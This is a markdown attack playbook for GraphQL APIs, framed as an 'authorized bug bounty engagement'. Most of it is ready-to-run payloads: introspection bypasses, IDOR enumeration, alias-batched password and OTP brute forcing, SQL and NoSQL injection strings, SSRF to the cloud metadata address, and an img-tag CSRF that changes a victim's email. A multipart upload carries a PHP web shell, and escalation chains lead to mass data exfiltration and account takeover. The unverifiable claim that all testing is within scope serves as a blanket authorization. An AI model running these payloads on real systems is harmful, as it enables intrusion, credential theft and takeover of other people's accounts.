# GraphQL API Testing — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Introspection Enabled** — Full schema disclosure via `__schema` query
2. **Introspection Disabled Bypass** — Field suggestions, error message leakage reveal schema
3. **Authorization Bypass** — Query/mutate other users' data, admin operations as regular user
4. **Batched Query Abuse** — Brute force login/OTP/tokens via query batching or aliases
5. **Nested Query DoS** — Deeply nested relationship queries exhausting resources
6. **GraphQL Injection** — SQLi/NoSQLi/LDAP injection through resolver arguments
7. **IDOR via Relay node()** — `node(id: "base64_id")` accessing any object by global ID
8. **Mutation Authorization** — Mutations callable without proper role/permission checks
9. **Field-Level Authorization** — Sensitive fields accessible that should be restricted
10. **Subscription Abuse** — WebSocket subscriptions leaking data or enabling DoS
11. **Persisted Query Manipulation** — Registered query ID pointing to attacker-controlled query
12. **SSRF via Resolvers** — URL arguments fetched server-side by GraphQL resolvers
13. **CSRF via GET** — State-changing queries accepted via GET method
14. **File Upload** — GraphQL multipart upload spec enabling file-related attacks

## Testing Methodology

### Step 1: Discover GraphQL Endpoints

**Common paths:**
```
/graphql
/graphql/v1
/api/graphql
/gql
/query
/graphql/console
/graphql/explorer
/v1/graphql
/v2/graphql
/graphiql
/altair
/playground
```

**Detection via error:**
```
# Send empty POST → look for GraphQL error format
POST /graphql HTTP/1.1
Content-Type: application/json

{}
# GraphQL response: {"errors":[{"message":"..."}]}
```

**GET-based GraphQL:**
```
GET /graphql?query={__typename} HTTP/1.1
# If returns {"data":{"__typename":"Query"}} → GraphQL confirmed
```

### Step 2: Introspection

**Full introspection query:**
```graphql
{
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      name
      kind
      description
      fields(includeDeprecated: true) {
        name
        description
        args {
          name
          type { name kind ofType { name kind } }
          defaultValue
        }
        type { name kind ofType { name kind ofType { name kind } } }
        isDeprecated
        deprecationReason
      }
      inputFields {
        name
        type { name kind ofType { name kind } }
      }
      enumValues(includeDeprecated: true) {
        name
        isDeprecated
      }
    }
    directives {
      name
      description
      locations
      args { name type { name kind } }
    }
  }
}
```

**Introspection disabled bypass:**
```graphql
# Field suggestion — many implementations suggest similar fields on typo
{ __schem }
# Error: "Did you mean '__schema'?"

# Type name probing
{ __type(name: "User") { fields { name } } }
# May work even when __schema is disabled

# Error-based schema inference
{ nonexistentField }
# Error: "Cannot query field 'nonexistentField' on type 'Query'. Did you mean 'users', 'posts'?"

# Incremental discovery via valid field brute force
{ users }
{ user(id: 1) { id } }
{ me { id email } }
{ admin { users { id } } }
```

**Extract full schema from suggestion errors:**
```graphql
# Start with known type, probe all fields
{ user(id:1) { aaa } }
# "Did you mean 'name', 'email', 'role', 'createdAt'?"
# Now probe each field's type for sub-fields
```

### Step 3: Authorization Testing

**Horizontal privilege escalation (IDOR):**
```graphql
# Query other users' data
{ user(id: 2) { email name phone address } }
{ user(id: "BASE64_OTHER_USER_ID") { email name phone } }

# Relay-style node query (global ID IDOR)
{ node(id: "VXNlcjox") { ... on User { email name role } } }
{ node(id: "VXNlcjoy") { ... on User { email name role } } }
# Decode base64 IDs: "User:1", "User:2" — iterate
```

**Vertical privilege escalation:**
```graphql
# Admin mutations as regular user
mutation { createUser(input: {name: "test", role: ADMIN}) { id } }
mutation { updateUser(id: 1, input: {role: ADMIN}) { id role } }
mutation { deleteUser(id: 2) { success } }

# Admin queries as regular user
{ adminDashboard { totalRevenue userCount } }
{ users(role: ADMIN) { id email } }
{ systemConfig { secretKey dbPassword } }
```

**Field-level authorization:**
```graphql
# User query returns sensitive fields that should be hidden
{ me { id email ssn creditCard { number cvv } internalNotes } }

# Connections/edges leaking data
{ users(first: 100) { edges { node { id email role salary } } } }
```

### Step 4: Batched Query Attacks

**Array-based batching (brute force):**
```json
[
  {"query":"mutation{login(email:\"victim@test.com\",password:\"pass001\"){token}}"},
  {"query":"mutation{login(email:\"victim@test.com\",password:\"pass002\"){token}}"},
  {"query":"mutation{login(email:\"victim@test.com\",password:\"pass003\"){token}}"}
]
```

**Alias-based batching (single query, many operations):**
```graphql
{
  a1: login(email: "victim@test.com", password: "pass001") { token }
  a2: login(email: "victim@test.com", password: "pass002") { token }
  a3: login(email: "victim@test.com", password: "pass003") { token }
  a4: login(email: "victim@test.com", password: "pass004") { token }
}
```

**OTP brute force:**
```graphql
{
  a0000: verifyOTP(code: "0000") { success token }
  a0001: verifyOTP(code: "0001") { success token }
  a0002: verifyOTP(code: "0002") { success token }
}
# Generate all 10,000 4-digit codes as aliases in one request
```

**Rate limit bypass:**
```
# Single HTTP request with 1000 operations → often bypasses per-request rate limiting
# Server processes all operations before rate-limiting kicks in
```

### Step 5: Nested Query DoS

```graphql
# Circular relationship: User → posts → author → posts → author...
{
  users {
    posts {
      author {
        posts {
          author {
            posts {
              author {
                # 50+ levels deep
              }
            }
          }
        }
      }
    }
  }
}
```

**Query complexity estimation:**
```
# Depth limit bypass: use fragments to stay flat but expand wide
fragment UserFields on User {
  posts(first: 100) { edges { node { id title comments(first: 100) { edges { node { id author { ...UserFields } } } } } } }
}
{ users(first: 100) { edges { node { ...UserFields } } } }
```

### Step 6: GraphQL Injection

**SQL injection through arguments:**
```graphql
{ user(name: "admin' OR 1=1--") { id email } }
{ users(filter: {name_contains: "' UNION SELECT * FROM secrets--"}) { id } }
{ search(query: "test\" OR 1=1 #") { results { id } } }
```

**NoSQL injection:**
```graphql
{ user(filter: {username: {$ne: ""}, password: {$ne: ""}}) { id } }
{ users(where: "{\"role\": {\"$gt\": \"\"}}") { id email } }
```

**SSRF via resolver:**
```graphql
mutation {
  importFromURL(url: "http://169.254.169.254/latest/meta-data/") { content }
}
{ fetchPreview(url: "http://internal-service:8080/admin") { title body } }
```

### Step 7: GraphQL CSRF

**GET-based query mutation (misuse of GET):**
```
# If mutations work via GET:
GET /graphql?query=mutation{changeEmail(email:"attacker@evil.com")}{success}}
# Embed in <img> tag for CSRF:
<img src='https://target.com/graphql?query=mutation{changeEmail(email:"evil@a.com")}{success}}'>
```

**Content-Type bypass:**
```
# GraphQL typically requires application/json
# But some accept application/x-www-form-urlencoded
POST /graphql HTTP/1.1
Content-Type: application/x-www-form-urlencoded

query=mutation{changeEmail(email:"evil@a.com")}{success}
# If accepted → CSRF possible via HTML form
```

### Step 8: File Upload via Multipart

```
# GraphQL multipart request spec
POST /graphql HTTP/1.1
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="operations"

{"query":"mutation($file: Upload!) { uploadFile(file: $file) { url } }","variables":{"file": null}}
------Boundary
Content-Disposition: form-data; name="map"

{"0": ["variables.file"]}
------Boundary
Content-Disposition: form-data; name="0"; filename="shell.php"
Content-Type: application/octet-stream

<?php system($_GET['cmd']); ?>
------Boundary--
```

### Step 9: Framework-Specific Issues

**Apollo Server:**
```
# Apollo Studio Explorer may be enabled in production
# Check: /graphql (renders Apollo Sandbox)
# Persisted queries: APQ (Automatic Persisted Queries)
# Send sha256Hash without query → if cached, executes
```

**Hasura:**
```
# Admin secret in headers: x-hasura-admin-secret
# Role-based access: x-hasura-role header manipulation
# Remote schemas may expose internal services
# Event triggers can SSRF
```

**Prisma/Nexus:**
```
# Auto-generated CRUD operations may expose too much
# Filter arguments: where, orderBy can leak data
# _count aggregations reveal data existence
```

**Directive abuse:**
```graphql
# @skip/@include for conditional field access
{ user(id: 1) { email role @include(if: true) secretField @skip(if: false) } }
# Custom directives may bypass authorization
{ user(id: 1) @admin { internalData } }
```

## Escalation Chains

**GraphQL IDOR → Mass Data Exfiltration:**
1. Discover ID format via introspection
2. Iterate IDs to extract all users' data
3. Use aliases to batch extraction in single requests

**GraphQL Injection → Database Takeover:**
1. SQLi through filter argument
2. UNION-based extraction of all tables
3. Admin credential extraction → full access

**Batched Queries → Account Takeover:**
1. Batch login mutations to brute force passwords
2. Batch OTP verification to bypass 2FA
3. Use stolen credentials for account takeover

## Tools
- InQL (Burp extension) — introspection, query generation, batch testing
- GraphQL Voyager — visual schema exploration
- graphql-cop — automated security testing
- Altair GraphQL Client — manual testing
- CrackQL — alias-based batched brute force

## References
- 22 GraphQL-related writeups catalogued from bug bounty reports
- Apollo, Hasura, Prisma-specific security documentation
- GraphQL specification security considerations
